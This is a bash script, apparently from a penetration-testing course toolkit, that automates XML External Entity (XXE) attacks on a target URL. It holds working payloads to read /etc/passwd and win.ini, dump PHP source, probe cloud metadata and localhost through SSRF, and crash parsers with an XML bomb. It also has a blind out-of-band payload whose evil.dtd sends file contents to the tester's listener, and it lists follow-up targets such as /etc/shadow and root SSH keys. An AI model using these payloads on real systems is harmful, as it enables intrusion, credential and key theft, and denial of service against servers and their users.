#!/usr/bin/env bash

# ============================================================
# CPENT Toolkit - XXE (XML External Entity) Tester
#
# Usage:
#   ./xxe_tester.sh <URL> [PARAM_NAME] [OUTPUT_DIR]
#
# Example:
#   ./xxe_tester.sh "http://10.10.10.10/upload" "xmldata" ./xxe_out
#   ./xxe_tester.sh "http://10.10.10.10/api/parse"
#
# Authorized lab/assessment environments only.
# ============================================================

set -u

TARGET_URL="${1:-}"
PARAM="${2:-xml}"
OUT="${3:-/tmp/xxe_$(date +%s)}"

if [[ -z "$TARGET_URL" ]]; then
    echo "Usage: $0 <TARGET_URL> [PARAM_NAME] [OUTPUT_DIR]"
    exit 1
fi

mkdir -p "$OUT"

CYAN='\033[0;36m'; GREEN='\033[0;32m'; YELLOW='\033[1;33m'
RED='\033[0;31m'; BLUE='\033[0;34m'; NC='\033[0m'

ok()   { echo -e "${GREEN}[+]${NC} $1"; }
warn() { echo -e "${YELLOW}[!]${NC} $1"; }
info() { echo -e "${BLUE}[*]${NC} $1"; }
hit()  { echo -e "${RED}[!!!]${NC} $1"; }

echo -e "${CYAN}"
echo "╔══════════════════════════════════════════════════════════╗"
echo "║              XXE INJECTION TESTER                       ║"
echo "╚══════════════════════════════════════════════════════════╝"
echo -e "${NC}"
echo "Target : $TARGET_URL"
echo "Param  : $PARAM"
echo "Output : $OUT"
echo

# ─────────────────────────────────────────────
# XXE Payloads
# ─────────────────────────────────────────────

# 1. Classic file read
XXE_PASSWD='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<root><data>&xxe;</data></root>'

# 2. Windows file read
XXE_WIN='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini">
]>
<root><data>&xxe;</data></root>'

# 3. PHP filter (base64 encode source code)
XXE_PHP='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/etc/passwd">
]>
<root><data>&xxe;</data></root>'

# 4. SSRF via XXE (reach internal services)
XXE_SSRF_INTERNAL='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">
]>
<root><data>&xxe;</data></root>'

XXE_SSRF_LOCALHOST='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "http://localhost:8080/">
]>
<root><data>&xxe;</data></root>'

# 5. Blind XXE with OOB (needs your listener)
# A fixed field index ($7) breaks on a VPN/tunnel default route with no
# gateway hop - e.g. HTB's OpenVPN tun0 - silently grabbing the trailing
# uid value instead of the real IP. Search for the field after the
# literal "src" token instead, which works with or without a gateway.
KALI_IP=$(ip route get 1 2>/dev/null | awk '{for(i=1;i<=NF;i++) if ($i=="src") {print $(i+1); exit}}')
[[ -z "$KALI_IP" ]] && KALI_IP="KALI_IP"
XXE_OOB='<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [
  <!ENTITY % remote SYSTEM "http://'"$KALI_IP"':8080/evil.dtd">
  %remote;
]>
<root><data>&exfil;</data></root>'

# 6. Blind XXE — evil.dtd content to serve
EVIL_DTD='<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % wrap "<!ENTITY exfil SYSTEM '"'"'http://'"$KALI_IP"':8080/?data=%file;'"'"'>">
%wrap;'

# 7. XXE via XInclude (when DOCTYPE not allowed)
XXE_XINCLUDE='<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/passwd" parse="text"/>
</root>'

# 8. XXE DoS (Billion Laughs — XML Bomb, for testing only)
XXE_DOS='<?xml version="1.0"?>
<!DOCTYPE lolz [
  <!ENTITY lol "lol">
  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
]>
<root>&lol4;</root>'

# ─────────────────────────────────────────────
# Save payloads to files
# ─────────────────────────────────────────────
echo "$XXE_PASSWD"     > "$OUT/xxe_linux_passwd.xml"
echo "$XXE_WIN"        > "$OUT/xxe_windows_ini.xml"
echo "$XXE_PHP"        > "$OUT/xxe_php_filter.xml"
echo "$XXE_SSRF_INTERNAL" > "$OUT/xxe_ssrf_aws_metadata.xml"
echo "$XXE_SSRF_LOCALHOST" > "$OUT/xxe_ssrf_localhost.xml"
echo "$XXE_OOB"        > "$OUT/xxe_blind_oob.xml"
echo "$EVIL_DTD"       > "$OUT/evil.dtd"
echo "$XXE_XINCLUDE"   > "$OUT/xxe_xinclude.xml"
ok "Payload files saved to: $OUT/"
echo

# ─────────────────────────────────────────────
# Test function
# ─────────────────────────────────────────────
test_xxe() {
    local name="$1" payload_file="$2"
    info "Testing: $name"

    RESPONSE=$(curl -sk \
        --max-time 10 \
        -X POST \
        -H "Content-Type: application/xml" \
        --data-binary "@${payload_file}" \
        -w "\n###STATUS###%{http_code}" \
        "$TARGET_URL" 2>/dev/null)

    # The marker itself is made of '#' characters, so splitting on '#'
    # with cut -f4 lands on the literal word "STATUS", not the code
    # that follows it. Use a lookbehind instead.
    HTTP_CODE=$(echo "$RESPONSE" | grep -oP '###STATUS###\K[0-9]+')
    BODY=$(echo "$RESPONSE" | grep -v "###STATUS###")

    if echo "$BODY" | grep -qiE 'root:x:|root::|daemon:|bin:/bin|nobody:|\\[boot loader\\]|for 16-bit'; then
        hit "XXE CONFIRMED: $name (HTTP $HTTP_CODE)"
        echo "$BODY" > "$OUT/hit_${name// /_}.txt"
        echo "$BODY" | head -n 20
    elif echo "$BODY" | grep -qiE 'error|exception|parse|entity|xmlparser|SAXParser'; then
        warn "XML parsing detected (may be vulnerable): $name"
    else
        echo "  [HTTP $HTTP_CODE] No clear indicator for $name"
    fi
}

# ─────────────────────────────────────────────
# Run tests
# ─────────────────────────────────────────────
info "Running XXE tests against: $TARGET_URL"
echo

test_xxe "Linux /etc/passwd" "$OUT/xxe_linux_passwd.xml"
test_xxe "Windows win.ini"   "$OUT/xxe_windows_ini.xml"
test_xxe "PHP filter b64"    "$OUT/xxe_php_filter.xml"
test_xxe "SSRF AWS metadata" "$OUT/xxe_ssrf_aws_metadata.xml"
test_xxe "SSRF localhost"    "$OUT/xxe_ssrf_localhost.xml"
test_xxe "XInclude"          "$OUT/xxe_xinclude.xml"

echo

# ─────────────────────────────────────────────
# Blind XXE Setup Instructions
# ─────────────────────────────────────────────
echo -e "${CYAN}"
echo "============================================================"
echo "      BLIND XXE / OOB EXFILTRATION SETUP"
echo "============================================================"
echo -e "${NC}"

echo -e "${GREEN}[Step 1] Start HTTP listener on Kali to receive OOB data:${NC}"
echo "  # Option A - Simple:"
echo "  python3 -m http.server 8080 --directory $OUT/"
echo
echo "  # Option B - With logging:"
echo "  python3 -c \""
echo "  import http.server, urllib.parse"
echo "  class H(http.server.BaseHTTPRequestHandler):"
echo "    def do_GET(self):"
echo "      print('[DATA]', urllib.parse.unquote(self.path))"
echo "      self.send_response(200); self.end_headers()"
echo "  http.server.HTTPServer(('', 8080), H).serve_forever()\""
echo
echo -e "${GREEN}[Step 2] Serve evil.dtd and send blind XXE payload:${NC}"
echo "  # evil.dtd is at: $OUT/evil.dtd"
echo "  # Exfiltrated data arrives as HTTP GET query string: /?data=<FILE_CONTENTS>"
echo
echo "  curl -X POST $TARGET_URL \\"
echo "    -H 'Content-Type: application/xml' \\"
echo "    --data '@$OUT/xxe_blind_oob.xml'"
echo

echo -e "${GREEN}[Step 3] Read specific files via OOB XXE:${NC}"
echo "  # Modify evil.dtd to target different files:"
echo "  # file:///etc/shadow"
echo "  # file:///root/.ssh/id_rsa"
echo "  # file:///var/www/html/config.php"
echo "  # file:///C:/Windows/System32/drivers/etc/hosts"
echo

echo -e "${GREEN}[Step 4] Decode PHP filter output:${NC}"
echo "  echo '<BASE64_OUTPUT>' | base64 -d > decoded_source.php"
echo "  cat decoded_source.php | grep -Ei 'password|db_pass|secret'"
echo

ok "All XXE payloads saved to: $OUT"
ok "evil.dtd to serve: $OUT/evil.dtd"
